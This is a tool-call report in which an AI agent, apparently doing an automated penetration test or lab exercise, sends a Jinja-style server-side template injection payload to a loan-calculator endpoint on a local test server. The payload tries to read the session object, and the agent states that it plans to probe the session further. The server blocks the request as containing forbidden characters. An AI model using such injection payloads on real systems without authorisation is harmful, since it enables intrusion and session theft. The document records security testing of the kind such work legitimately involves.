# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: session_format_test
- **Call ID**: 3JDNjddA1wZw2NcsaFyCAszC8bC

## Parameters

Parameter generation took **5.70s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "session_format_test",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print('%(user_id)s' % session)%}&payment=1&term=1",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "no",
    "https": "auto"
  },
  "call_expectations": "~5s; 200 with loan_principal=1 means session supports % formatting (confirmed dict access, proceed to oracle on session string); 500 means session not a mapping or key error; 400 not-a-number means session value is non-numeric (unexpected)"
}
```

<|TOOL_PARAM_headers_mUnG4|>
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
<|TOOL_PARAM_headers_END_mUnG4|>
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print('%(user_id)s' % session)%}&payment=1&term=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (346 bytes):
GET /total_loan_payments?principal=%7B%25print%28%27%25%28user_id%29s%27+%25+session%29%25%7D&payment=1&term=1 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 84ns, connect: 219.603µs, server: 2.712035ms, total: 3.265683ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-1306302763.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 05:43:46 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
